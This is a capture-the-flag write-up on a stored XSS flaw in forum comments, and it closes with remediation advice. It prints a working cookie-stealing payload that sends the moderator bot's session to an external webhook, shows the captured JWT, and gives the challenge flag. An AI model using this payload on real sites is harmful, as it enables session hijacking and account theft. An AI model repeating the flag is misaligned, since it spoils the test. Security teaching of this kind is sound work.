# Stored XSS — Forum Comments (exfiltrate the moderation bot's cookie to a webhook)

**Flag:** `FLAG{xss_st0r3d_1s_n0t_4_f34tur3_w1l}`

Forum comments are stored and rendered **without any sanitization** (the form
even advertises *"HTML is supported for formatting"*), and there is **no CSP**.
So a comment can contain executable HTML/JS. Two leaked facts turn this into
account theft:

- A **moderation bot** *"opens every thread with a live session"* (hint in the
  forum page source).
- Session/flag cookies are **not httpOnly** (`httponly=false` on the staff
  status panel), so JavaScript can read `document.cookie`.

Plant a comment that steals the viewer's cookie and sends it to an
attacker-controlled **webhook**; when the bot opens the thread, its **flag
cookie** lands in our webhook log.

Here is how I found it, step by step.

---

### 1. The injection point: forum comments

`POST /forum/<id>/comment` stores raw HTML — a `<script>` or `<img onerror>`
survives and executes for anyone who opens the thread.

![Comment form — HTML is supported](Resources/Screenshot-1.jpg)

### 2. The payload

A `<script>` injected via the DOM wouldn't run, so I used an image error
handler, which fires on load and beacons `document.cookie` to an
attacker-controlled webhook:

```html
<img src=x onerror="new Image().src='https://webhook.site/<token>?c='+encodeURIComponent(document.cookie)">
```

(The VM has outbound internet, so a public `webhook.site` endpoint works. If you
prefer to keep the data local, point it at a listener on `10.0.2.2:8099` — the
host address reachable from the guest, VirtualBox NAT gateway — which is what
`exploit.sh` does.)

### 3. The bot's flag cookie lands in the webhook

Within ~20s the **moderator** bot opened the thread, the payload fired in its
session, and its cookie — including the non-httpOnly flag cookie — arrived at the
webhook. The request comes from the VM's public IP with `referer`/`origin`
`http://127.0.0.1:4942/`, and the query string carries the stolen session + flag:

```
GET ...?c=session=eyJhbGci…(moderator JWT)…; flag=FLAG{xss_st0r3d_1s_n0t_4_f34tur3_w1l}
```

![webhook.site captures the bot's session and flag](Resources/Screenshot-2.jpg)

See `exploit.sh` for the automated version (starts the webhook → plants the
payload → prints the flag).

---

## Why it's bad

Stored XSS runs attacker JS in every visitor's browser — here it hijacks a
privileged moderation account by stealing its cookie to a remote server. Because
the cookie isn't httpOnly and there's no CSP, a one-line comment is enough; the
same payload could deface the forum, spread to every reader, or pivot further.

## Fix

- **Escape/encode** all user content on output; never render raw user HTML. If
  rich text is required, sanitize with an allow-list (e.g. DOMPurify) server-side.
- Set session/auth cookies **`HttpOnly`**, `Secure`, `SameSite`.
- Add a restrictive **Content-Security-Policy** (no inline scripts/handlers,
  restrict `connect-src`/`img-src` to block exfil beacons).
- Don't run a bot with a live privileged session against untrusted content.
